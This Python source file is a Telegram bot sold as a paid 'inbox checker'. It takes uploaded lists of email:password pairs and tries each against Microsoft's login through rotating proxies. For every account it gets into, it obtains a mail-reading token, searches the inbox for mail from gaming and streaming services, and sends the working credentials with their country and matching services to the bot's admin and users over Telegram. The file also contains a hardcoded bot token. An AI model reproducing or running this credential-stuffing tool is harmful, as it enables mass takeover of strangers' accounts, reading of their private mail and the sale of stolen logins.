import sys, os, re, json, time, random, threading, requests, zipfile, io, configparser, concurrent.futures
from urllib.parse import urlparse, parse_qs
from datetime import datetime, timedelta
import urllib3
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ============================================================
# AYARLAR
# ============================================================
BOT_TOKEN = "9284156695:AAEJdakK06BTNwQ9WsxPBneHe5644GiEREU"
ADMIN_ID = 7969180514
ADMIN_USERNAME = "@admin"

ADMIN_THREAD = 5
KEY_FILE = "keys.json"
USER_FILE = "users.json"
ZIP_FILE = "Sonuclar.zip"

user_proxies = {}
proxy_waiting = {}
user_proxy_index = {}
tarama_durdur = {}
multi_bekleyen = {}
bekleyen_hesaplar = {}
keys_db = {}
users_db = {}
bakim_modu = False

# Bayraklar
FLAG_MAP = {
    "US": "🇺🇸", "GB": "🇬🇧", "UK": "🇬🇧", "CA": "🇨🇦", "AU": "🇦🇺", "DE": "🇩🇪",
    "FR": "🇫🇷", "IT": "🇮🇹", "ES": "🇪🇸", "BR": "🇧🇷", "IN": "🇮🇳", "JP": "🇯🇵",
    "KR": "🇰🇷", "CN": "🇨🇳", "RU": "🇷🇺", "MX": "🇲🇽", "SA": "🇸🇦", "AE": "🇦🇪",
    "TR": "🇹🇷", "NL": "🇳🇱", "SE": "🇸🇪", "NO": "🇳🇴", "DK": "🇩🇰", "FI": "🇫🇮",
    "PL": "🇵🇱", "CZ": "🇨🇿", "GR": "🇬🇷", "PT": "🇵🇹", "IE": "🇮🇪", "CH": "🇨🇭",
    "AT": "🇦🇹", "BE": "🇧🇪", "LU": "🇱🇺", "IS": "🇮🇸", "NZ": "🇳🇿", "SG": "🇸🇬",
    "MY": "🇲🇾", "ID": "🇮🇩", "TH": "🇹🇭", "VN": "🇻🇳", "PH": "🇵🇭", "AR": "🇦🇷",
    "CL": "🇨🇱", "CO": "🇨🇴", "PE": "🇵🇪", "EG": "🇪🇬", "BS": "🇧🇸", "HK": "🇭🇰",
}

def get_flag(code):
    return FLAG_MAP.get((code or "").upper(), "🏴")

GAME_EMAILS = {
    "supercell": {"email": "noreply@id.supercell.com", "label": "🎮 SUPERCELL"},
    "supercell2": {"email": "no-reply@email.supercell.com", "label": "🎮 SUPERCELL2"},
    "konami": {"email": "konami-info@konami.net", "label": "🕹️ KONAMI"},
    "efootball_coin": {"email": None, "label": "⚽ EFOOTBALL COIN", "content_search": "eFootball™ Coin"},
    "pubg": {"email": "noreply@pubgmobile.com", "label": "🔫 PUBG"},
    "pubg2": {"email": "noreply@mail.pubgmobile.com", "label": "🔫 PUBG2"},
    "pubg3": {"email": None, "label": "🔫 PUBG3", "content_search": "PUBG Mobile Shop"},
    "ea": {"email": "EA@e.ea.com", "label": "⚽ EA"},
    "epic": {"email": "help@acct.epicgames.com", "label": "🎯 EPIC"},
    "steam": {"email": "noreply@steampowered.com", "label": "🎮 STEAM"},
    "riot": {"email": "noreply@mail.accounts.riotgames.com", "label": "⚔️ RIOT"},
    "roblox": {"email": "no-reply@roblox.com", "label": "🎲 ROBLOX"},
    "discord": {"email": "noreply@discord.com", "label": "💬 DISCORD"},
    "mojang": {"email": "noreply@mojang.com", "label": "⛏️ MOJANG"},
    "tiktok": {"email": "register@account.tiktok.com", "label": "🎵 TIKTOK"},
    "netflix": {"email": "info@account.netflix.com", "label": "🎬 NETFLIX"},
    "g2g": {"email": "noreply@g2g.com", "label": "🛒 G2G"},
}

PLANS = {
    "free": {"name": "Free", "daily_limit": 5000, "single_limit": 1500, "duration": None, "thread": 5},
    "daily": {"name": "Daily", "daily_limit": 0, "single_limit": 3000, "duration": 24, "thread": 10},
    "weekly": {"name": "Weekly", "daily_limit": 0, "single_limit": 5000, "duration": 168, "thread": 15},
    "monthly": {"name": "Monthly", "daily_limit": 0, "single_limit": 7000, "duration": 720, "thread": 20},
    "admin": {"name": "Admin", "daily_limit": 0, "single_limit": 0, "duration": None, "thread": None},
}

# ============================================================
# VERİTABANI VE YARDIMCI FONKSİYONLAR
# ============================================================
def load_db():
    global keys_db, users_db
    try:
        if os.path.exists(KEY_FILE):
            with open(KEY_FILE, 'r') as f: keys_db = json.load(f)
    except: keys_db = {}
    try:
        if os.path.exists(USER_FILE):
            with open(USER_FILE, 'r') as f: users_db = json.load(f)
    except: users_db = {}

def save_db():
    try:
        with open(KEY_FILE, 'w') as f: json.dump(keys_db, f, indent=2)
    except: pass
    try:
        with open(USER_FILE, 'w') as f: json.dump(users_db, f, indent=2)
    except: pass

def get_user_plan(chat_id):
    if str(chat_id) == str(ADMIN_ID): return "admin"
    user_id = str(chat_id)
    if user_id in users_db:
        user_data = users_db[user_id]
        plan = user_data.get("plan", "free")
        key_expires = user_data.get("key_expires")
        if plan != "free" and key_expires:
            expiry = datetime.fromisoformat(key_expires)
            if datetime.now() > expiry:
                users_db[user_id]["plan"] = "free"
                users_db[user_id]["key_expires"] = None
                users_db[user_id]["daily_used"] = 0
                save_db()
                send_message(chat_id, "⚠️ YOUR PLAN HAS EXPIRED\n\n📋 New Plan: Free")
                return "free"
            return plan
        return plan
    users_db[user_id] = {"plan": "free", "daily_used": 0, "last_reset": datetime.now().strftime('%Y-%m-%d')}
    save_db()
    return "free"

def get_plan_info(plan): return PLANS.get(plan, PLANS["free"])

def check_daily_reset(chat_id):
    user_id = str(chat_id)
    if user_id in users_db:
        today = datetime.now().strftime('%Y-%m-%d')
        if users_db[user_id].get("last_reset", today) != today:
            users_db[user_id]["daily_used"] = 0
            users_db[user_id]["last_reset"] = today
            save_db()

def get_remaining_daily(chat_id):
    check_daily_reset(chat_id)
    plan = get_user_plan(chat_id)
    daily_limit = get_plan_info(plan)["daily_limit"]
    if daily_limit == 0: return 999999999
    return daily_limit - users_db.get(str(chat_id), {}).get("daily_used", 0)

def send_message(chat_id, text, reply_markup=None):
    try:
        data = {"chat_id": chat_id, "text": text}
        if reply_markup: data["reply_markup"] = json.dumps(reply_markup)
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", data=data, timeout=15)
    except: pass

def send_document(chat_id, filepath):
    try:
        with open(filepath, 'rb') as f:
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument",
                          data={"chat_id": chat_id},
                          files={"document": (os.path.basename(filepath), f)}, timeout=60)
    except: pass

def download_file(file_id):
    try:
        file_info = requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/getFile", params={"file_id": file_id}, timeout=15).json()
        if not file_info.get("ok"): return None
        file_url = f"https://api.telegram.org/file/bot{BOT_TOKEN}/{file_info['result']['file_path']}"
        return requests.get(file_url, timeout=60).text
    except: return None

def load_user_proxies(chat_id, content):
    user_id = str(chat_id)
    user_proxies[user_id] = []
    user_proxy_index[user_id] = 0
    for line in content.strip().split('\n'):
        line = line.strip()
        if line and not line.startswith('#'):
            user_proxies[user_id].append(line)
    return len(user_proxies[user_id])

def get_user_proxy(chat_id):
    user_id = str(chat_id)
    if user_id in user_proxies and user_proxies[user_id]:
        idx = user_proxy_index.get(user_id, 0)
        proxy = user_proxies[user_id][idx % len(user_proxies[user_id])]
        user_proxy_index[user_id] = idx + 1
        return proxy
    return None

def format_proxy(p):
    if not p: return None
    p = p.strip()
    if "://" in p: return p
    parts = p.split(":")
    if len(parts) == 4: return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    return f"http://{p}"

def generate_key(key_type):
    import secrets, string
    chars = string.ascii_uppercase + string.digits
    code = ''.join(secrets.choice(chars) for _ in range(4))
    code2 = ''.join(secrets.choice(chars) for _ in range(4))
    key = f"CT-{key_type.upper()}-{code}-{code2}"
    keys_db[key] = {"type": key_type, "expires": None, "bound_to": None, "created": datetime.now().isoformat()}
    save_db()
    return key

def cokludosyayukle(dosya_listesi):
    tum_hesaplar = []
    for dosya in dosya_listesi:
        if not os.path.exists(dosya): continue
        try:
            with open(dosya, 'r', encoding='utf-8', errors='ignore') as f:
                for l in f:
                    if ':' in l and not l.startswith('#'):
                        parts = l.strip().split(':', 1)
                        if parts[0].strip() and parts[1].strip() and '@' in parts[0]:
                            tum_hesaplar.append(f"{parts[0].strip()}:{parts[1].strip()}")
        except: pass
    return list(dict.fromkeys(tum_hesaplar))

# ============================================================
# MOTOR (GRAPH API)
# ============================================================
class MicrosoftInboxChecker:
    def __init__(self, email, password, proxy=None):
        self.email = email
        self.password = password
        self.proxy = proxy
        self.s = requests.Session()
        if proxy: self.s.proxies = {"http": proxy, "https": proxy}
        self.cid = None
        self.country = "Unknown"
        self.sFTTag_url = 'https://login.live.com/oauth20_authorize.srf?client_id=00000000402B5328&redirect_uri=https://login.live.com/oauth20_desktop.srf&scope=service::user.auth.xboxlive.com::MBI_SSL&display=touch&response_type=token&locale=en'

    def get_urlPost_sFTTag(self):
        for _ in range(3):
            try:
                headers = {'User-Agent': "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/119.0.0.0 Safari/537.36"}
                text = self.s.get(self.sFTTag_url, headers=headers, timeout=15, verify=False).text
                match = re.search('value=\\\\\\"(.+?)\\\\\\"', text, re.S) or re.search('value="(.+?)"', text, re.S)
                if match:
                    sFTTag = match.group(1)
                    match = re.search('"urlPost":"(.+?)"', text, re.S) or re.search('<form.*?action="(.+?)"', text, re.S)
                    if match: return match.group(1).replace('&amp;', '&'), sFTTag
            except: pass
            time.sleep(0.5)
        return None, None

    def login(self):
        urlPost, sFTTag = self.get_urlPost_sFTTag()
        if not urlPost or not sFTTag: return 'BAD'
        try:
            data = {'login': self.email, 'loginfmt': self.email, 'passwd': self.password, 'PPFT': sFTTag}
            headers = {'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/91.0.4472.124"}
            r = self.s.post(urlPost, data=data, headers=headers, allow_redirects=True, timeout=15, verify=False)
            
            if '#' in r.url and r.url != self.sFTTag_url:
                token = parse_qs(urlparse(r.url).fragment).get('access_token', ['None'])[0]
                if token != 'None': return 'SUCCESS'
                
            if any(v in r.text for v in ['recover?mkt', 'identity/confirm?mkt', 'Email/Confirm?mkt']):
                return '2FA'
            return 'BAD'
        except: return 'ERROR'

    def get_graph_token(self):
        try:
            client_id = '0000000048170EF2'
            scope = 'https://graph.microsoft.com/User.Read https://graph.microsoft.com/Mail.Read'
            auth_url = f'https://login.live.com/oauth20_authorize.srf?client_id={client_id}&response_type=token&scope={scope}&redirect_uri=https://login.live.com/oauth20_desktop.srf&prompt=none'
            r = self.s.get(auth_url, timeout=15, verify=False)
            return parse_qs(urlparse(r.url).fragment).get('access_token', [None])[0]
        except: return None

    def get_profile_via_graph(self, token):
        try:
            headers = {'Authorization': f'Bearer {token}'}
            r = self.s.get('https://graph.microsoft.com/v1.0/me', headers=headers, timeout=10, verify=False)
            if r.status_code == 200:
                data = r.json()
                self.country = data.get('country', 'Unknown')
                return True
        except: return False

    def check_inbox(self):
        token = self.get_graph_token()
        if not token: return []
        found_hits = []
        headers = {'Authorization': f'Bearer {token}'}
        for key, data in GAME_EMAILS.items():
            if not data.get("email") and not data.get("content_search"): continue
            
            if data.get("email"):
                query = f'from:{data["email"]}'
            else:
                query = f'"{data["content_search"]}"'
                
            try:
                url = f"https://graph.microsoft.com/v1.0/me/messages?$search='{query}'&$select=subject&$top=1"
                r = self.s.get(url, headers=headers, timeout=10, verify=False)
                if r.status_code == 200 and len(r.json().get('value', [])) > 0:
                    found_hits.append(data['label'])
            except: pass
            time.sleep(0.2)
        return found_hits

# ============================================================
# TARAMA VE RAPORLAMA (ZIP)
# ============================================================
def tarama_yap(chat_id, accounts, dosya_adi):
    plan_name = get_user_plan(chat_id)
    thread_sayisi = ADMIN_THREAD if str(chat_id) == str(ADMIN_ID) else get_plan_info(plan_name)["thread"]
    
    dogrudogru = len(accounts)
    baslangic = time.time()
    tarama_durdur[chat_id] = False

    state = {"checked": 0, "hit": 0, "bad": 0, "twofa": 0, "errors": 0, "hits": [], "2fa_list": []}
    lock = threading.Lock()

    sent = requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", data={"chat_id": chat_id, "text": "⚡️ Tarama Başlıyor..."}, timeout=15).json()
    msg_id = sent["result"]["message_id"] if sent.get("ok") else None

    def check_one(combo):
        try:
            if tarama_durdur.get(chat_id, False): return
            
            # İşçi bazlı gecikme (Thread başına)
            time.sleep(random.uniform(0.1, 0.3))
            
            email, password = combo.split(":", 1)
            proxy_str = get_user_proxy(chat_id)
            formatted_proxy = format_proxy(proxy_str) if proxy_str else None
            c = MicrosoftInboxChecker(email, password, formatted_proxy)
            status = c.login()

            with lock:
                if status == "SUCCESS":
                    graph_token = c.get_graph_token()
                    if graph_token:
                        c.get_profile_via_graph(graph_token)
                    
                    hits = c.check_inbox()
                    if hits:
                        state["hit"] += 1
                        hits_str = ", ".join(hits)
                        flag = get_flag(c.country)
                        
                        line = f"{combo} | {flag} {c.country} | {hits_str}"
                        state["hits"].append(line)
                        print(f"[HIT] {line}", flush=True)
                        
                        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", 
                                      data={"chat_id": ADMIN_ID, "text": f"🎯 **HIT**\n`{combo}`\n🌐 Country: {flag} {c.country}\n📧 Mails: {hits_str}", "parse_mode": "Markdown"}, 
                                      timeout=15)
                elif status == "2FA":
                    state["twofa"] += 1
                    state["2fa_list"].append(combo)
                else:
                    state["bad"] += 1
        except Exception as e:
            with lock: state["errors"] += 1
        finally:
            with lock: state["checked"] += 1

    def progress_updater():
        while True:
            time.sleep(5)
            if tarama_durdur.get(chat_id, False) or state["checked"] >= dogrudogru: break
            
            with lock:
                checked, hit, twofa, bad = state["checked"], state["hit"], state["twofa"], state["bad"]
            
            yuzde = (checked / dogrudogru) * 100 if dogrudogru > 0 else 0
            m = f"⚡️ Tarama Devam Ediyor!\n\n📊 İlerleme: {checked}/{dogrudogru} (%{yuzde:.0f})\n✔️ HIT: {hit}\n🔒 2FA: {twofa}\n❌ BAD: {bad}\n\n🛑 /stop"
            if msg_id:
                try: requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/editMessageText", data={"chat_id": chat_id, "message_id": msg_id, "text": m}, timeout=15)
                except: pass

    threading.Thread(target=progress_updater, daemon=True).start()

    with concurrent.futures.ThreadPoolExecutor(max_workers=thread_sayisi) as executor:
        futures = {executor.submit(check_one, combo) for combo in accounts}
        for future in concurrent.futures.as_completed(futures):
            if tarama_durdur.get(chat_id, False):
                break
            try: future.result()
            except: pass

    try:
        with zipfile.ZipFile(ZIP_FILE, 'w', zipfile.ZIP_DEFLATED) as zf:
            if state["hits"]:
                zf.writestr("inbox.txt", "\n".join(state["hits"]))
            
            valid_lines = [h.split(" | ")[0] for h in state["hits"]]
            if valid_lines:
                zf.writestr("valid.txt", "\n".join(valid_lines))
                
            if state["2fa_list"]:
                zf.writestr("2fa.txt", "\n".join(state["2fa_list"]))
    except Exception as e:
        print(f"[ZIP ERROR] {e}", flush=True)

    ozet = f"✔️ {state['hit']}x Mail Hit\n\n📊 Toplam Hit: {state['hit']}\n🔒 2FA: {state['twofa']}\n❌ BAD: {state['bad']}\n\n🔥 Hit By : {ADMIN_USERNAME}"
    send_message(chat_id, ozet)

    if os.path.exists(ZIP_FILE) and os.path.getsize(ZIP_FILE) > 0:
        send_document(chat_id, ZIP_FILE)
        os.remove(ZIP_FILE)

# ============================================================
# MENÜLER
# ============================================================
def ana_menu(chat_id):
    if str(chat_id) == str(ADMIN_ID):
        plan, kalan, thread = "Admin", "Unlimited", ADMIN_THREAD
    else:
        plan_name = get_user_plan(chat_id)
        plan_info = get_plan_info(plan_name)
        plan, thread = plan_info["name"], plan_info["thread"]
        key_expires = users_db.get(str(chat_id), {}).get("key_expires")
        if key_expires and plan != "Free":
            remaining = datetime.fromisoformat(key_expires) - datetime.now()
            kalan = f"{remaining.days}d {(remaining.seconds // 3600)}h"
        else:
            kalan = "Unlimited"

    keyboard = {
        "inline_keyboard": [
            [{"text": "🚀 Check", "callback_data": "baslat"}, {"text": "📂 Multi Scan", "callback_data": "multi_start"}],
            [{"text": "📊 Status", "callback_data": "durum"}, {"text": "🔑 Enter Key", "callback_data": "key_giris"}],
            [{"text": "💰 Prices", "callback_data": "fiyatlar"}, {"text": "📡 Proxy", "callback_data": "proxy"}],
        ]
    }
    if str(chat_id) == str(ADMIN_ID):
        keyboard["inline_keyboard"].insert(0, [{"text": "⚡ Thread Settings", "callback_data": "thread_menu"}])
        keyboard["inline_keyboard"].insert(3, [{"text": "🔑 Create Key", "callback_data": "key_olustur"}])

    text = f"╔══════════════════════════════════════════════╗\n║     CRACKTURKEY INBOX CHECKER BOT            ║\n"
    if str(chat_id) == str(ADMIN_ID): text += f"║     👑 ADMIN PANEL 👑                        ║\n"
    text += f"╚══════════════════════════════════════════════╝\n\n📋 Plan: {plan}\n⏳ Remaining: {kalan}\n⚡ Thread: {thread}\n"
    send_message(chat_id, text, keyboard)

def proxy_menu(chat_id):
    count = len(user_proxies.get(str(chat_id), []))
    keyboard = {"inline_keyboard": [[{"text": "📥 Proxy Ekle", "callback_data": "proxy_ekle"}, {"text": "🗑️ Proxy Sil", "callback_data": "proxy_sil"}], [{"text": "🔙 Geri", "callback_data": "main_menu"}]]}
    send_message(chat_id, f"📡 PROXY MENU\n\nLoaded: {count} proxies", keyboard)

def durum_menu(chat_id):
    if str(chat_id) == str(ADMIN_ID):
        send_message(chat_id, f"👑 ADMIN STATUS\n\n⚡ Thread: {ADMIN_THREAD}\n\nKeys: {len(keys_db)}\nUsers: {len(users_db)}")
    else:
        plan_info = get_plan_info(get_user_plan(chat_id))
        send_message(chat_id, f"📊 STATUS PANEL\n\n📋 Plan: {plan_info['name']}\n📊 Daily: {users_db.get(str(chat_id), {}).get('daily_used', 0)}/{plan_info['daily_limit'] if plan_info['daily_limit']>0 else '∞'}\n⚡ Thread: {plan_info['thread']}")

def key_menu(chat_id):
    keyboard = {"inline_keyboard": [[{"text": "📅 Daily Key", "callback_data": "key_daily"}], [{"text": "📆 Weekly Key", "callback_data": "key_weekly"}], [{"text": "🗓️ Monthly Key", "callback_data": "key_monthly"}], [{"text": "🔙 Geri", "callback_data": "main_menu"}]]}
    send_message(chat_id, "🔑 CREATE KEY", keyboard)

def thread_menu(chat_id):
    keyboard = {
        "inline_keyboard": [
            [{"text": "1", "callback_data": "thread_1"}, {"text": "3", "callback_data": "thread_3"}, {"text": "5", "callback_data": "thread_5"}],
            [{"text": "10", "callback_data": "thread_10"}, {"text": "15", "callback_data": "thread_15"}, {"text": "20", "callback_data": "thread_20"}],
            [{"text": "30", "callback_data": "thread_30"}, {"text": "50", "callback_data": "thread_50"}],
            [{"text": "🔙 Geri", "callback_data": "main_menu"}],
        ]
    }
    send_message(chat_id, f"⚡ THREAD SETTINGS\n\nCurrent: {ADMIN_THREAD}", keyboard)

# ============================================================
# TELEGRAM DÖNGÜSÜ
# ============================================================
def telegram_bot():
    global offset, ADMIN_THREAD, bakim_modu
    load_db()
    offset = 0
    print("Bot started!")
    while True:
        try:
            r = requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates", params={"offset": offset, "timeout": 30}, timeout=35)
            data = r.json()
            if data.get("ok"):
                for update in data.get("result", []):
                    offset = update["update_id"] + 1
                    if "callback_query" in update:
                        cb = update["callback_query"]
                        chat_id, data_cb = cb["message"]["chat"]["id"], cb["data"]
                        if data_cb == "main_menu": ana_menu(chat_id)
                        elif data_cb == "durum": durum_menu(chat_id)
                        elif data_cb == "proxy": proxy_menu(chat_id)
                        elif data_cb == "proxy_ekle":
                            proxy_waiting[chat_id] = True
                            send_message(chat_id, "📥 Send your proxy file.")
                        elif data_cb == "proxy_sil":
                            user_proxies.pop(str(chat_id), None)
                            send_message(chat_id, "✅ Proxies removed.")
                            proxy_menu(chat_id)
                        elif data_cb == "baslat": send_message(chat_id, "📂 Send your combo file.")
                        elif data_cb == "multi_start":
                            send_message(chat_id, "📂 Send files. Type /bitti when done.")
                            multi_bekleyen[chat_id] = []
                        elif data_cb == "key_giris": send_message(chat_id, "🔑 /key LICENSE_KEY")
                        elif data_cb == "key_olustur" and str(chat_id) == str(ADMIN_ID): key_menu(chat_id)
                        elif data_cb == "key_daily" and str(chat_id) == str(ADMIN_ID): send_message(chat_id, f"✅ Key: {generate_key('daily')}")
                        elif data_cb == "key_weekly" and str(chat_id) == str(ADMIN_ID): send_message(chat_id, f"✅ Key: {generate_key('weekly')}")
                        elif data_cb == "key_monthly" and str(chat_id) == str(ADMIN_ID): send_message(chat_id, f"✅ Key: {generate_key('monthly')}")
                        elif data_cb == "thread_menu" and str(chat_id) == str(ADMIN_ID): thread_menu(chat_id)
                        elif data_cb.startswith("thread_") and str(chat_id) == str(ADMIN_ID):
                            ADMIN_THREAD = int(data_cb.split("_")[1])
                            send_message(chat_id, f"✅ Thread: {ADMIN_THREAD}")
                            ana_menu(chat_id)
                        continue
                    if "message" not in update: continue
                    msg = update["message"]
                    chat_id = msg["chat"]["id"]
                    text = msg.get("text", "")
                    
                    if "document" in msg:
                        file_id = msg["document"]["file_id"]
                        if chat_id in proxy_waiting:
                            content = download_file(file_id)
                            if content:
                                count = load_user_proxies(chat_id, content)
                                send_message(chat_id, f"✅ {count} proxies loaded!")
                            else: send_message(chat_id, "❌ Download failed.")
                            del proxy_waiting[chat_id]
                            continue
                        if chat_id in multi_bekleyen:
                            multi_bekleyen[chat_id].append(file_id)
                            send_message(chat_id, f"📂 Added. Total: {len(multi_bekleyen[chat_id])}. /bitti")
                        else:
                            send_message(chat_id, "📂 Downloading...")
                            content = download_file(file_id)
                            if content:
                                with open("uploaded_combo.txt", "w", encoding="utf-8") as f: f.write(content)
                                accounts = cokludosyayukle(["uploaded_combo.txt"])
                                if accounts:
                                    send_message(chat_id, f"🔱 {len(accounts)} accounts. Scanning...")
                                    user_id = str(chat_id)
                                    if user_id in users_db:
                                        users_db[user_id]["daily_used"] = users_db[user_id].get("daily_used", 0) + len(accounts)
                                        save_db()
                                    threading.Thread(target=tarama_yap, args=(chat_id, accounts, "combo"), daemon=True).start()
                                else: send_message(chat_id, "❌ No accounts found.")
                    elif text == "/start": ana_menu(chat_id)
                    elif text == "/stop":
                        tarama_durdur[chat_id] = True
                        send_message(chat_id, "⏹️ Stopping...")
                    elif text == "/durum": durum_menu(chat_id)
                    elif text == "/key " or text.startswith("/key "):
                        key = text.split(" ", 1)[1].strip() if " " in text else ""
                        if key in keys_db:
                            kd = keys_db[key]
                            keys_db[key]["bound_to"] = str(chat_id)
                            if not kd.get("expires"):
                                dur = PLANS[kd["type"]]["duration"]
                                if dur: keys_db[key]["expires"] = (datetime.now() + timedelta(hours=dur)).isoformat()
                            uid = str(chat_id)
                            if uid not in users_db: users_db[uid] = {}
                            users_db[uid]["plan"] = kd["type"]
                            users_db[uid]["key_expires"] = keys_db[key]["expires"]
                            users_db[uid]["daily_used"] = 0
                            save_db()
                            send_message(chat_id, f"✅ KEY ACTIVATED\n📋 Plan: {get_plan_info(kd['type'])['name']}")
                        else: send_message(chat_id, "❌ Invalid key.")
                    elif text == "/bitti":
                        if chat_id in multi_bekleyen and multi_bekleyen[chat_id]:
                            send_message(chat_id, "📂 Merging...")
                            tum = []
                            for fid in multi_bekleyen[chat_id]:
                                content = download_file(fid)
                                if content:
                                    with open(f"multi_{fid}.txt", "w", encoding="utf-8") as f: f.write(content)
                                    tum.extend(cokludosyayukle([f"multi_{fid}.txt"]))
                            benzersiz = list(dict.fromkeys(tum))
                            if benzersiz:
                                send_message(chat_id, f"🔱 {len(benzersiz)} accounts. Scanning...")
                                user_id = str(chat_id)
                                if user_id in users_db:
                                    users_db[user_id]["daily_used"] = users_db[user_id].get("daily_used", 0) + len(benzersiz)
                                    save_db()
                                threading.Thread(target=tarama_yap, args=(chat_id, benzersiz, "multi"), daemon=True).start()
                            else: send_message(chat_id, "❌ No valid accounts.")
                            del multi_bekleyen[chat_id]
                        else: send_message(chat_id, "❌ Start Multi Scan first.")
        except Exception as e:
            print(f"[LOOP] {e}", flush=True)
            time.sleep(5)

if __name__ == "__main__":
    telegram_bot()
